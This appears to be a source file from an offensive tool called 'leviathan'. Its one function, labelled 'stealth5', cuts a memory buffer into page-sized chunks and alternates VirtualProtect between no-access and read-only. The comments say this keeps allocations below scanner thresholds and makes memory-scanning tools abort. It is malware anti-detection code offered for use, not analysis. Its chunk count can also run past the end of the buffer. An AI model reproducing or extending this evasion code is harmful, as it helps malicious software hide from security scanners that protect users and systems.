#include "../include/leviathan.h"
/*
 * vad_split.c — split large allocations into many small VAD entries
 * below scanner thresholds, interleaved with PAGE_NOACCESS decoys so
 * byte-walkers abort.
 */
void lv_stealth5_vad_split(u8*buf,size_t len){
 /* page-aligned chunking with guard pages between them */
 size_t pg=0x1000;size_t chunks=(len/pg)+1;
 for(size_t c=0;c<chunks;c++){
  u8*chunk=buf+c*pg;
  if(c%2==1){DWORD old;VirtualProtect(chunk,pg,0x01,&old);}/* NOACCESS decoy */
  else{DWORD old;VirtualProtect(chunk,pg,0x04,&old);}/* READONLY */
 }
}
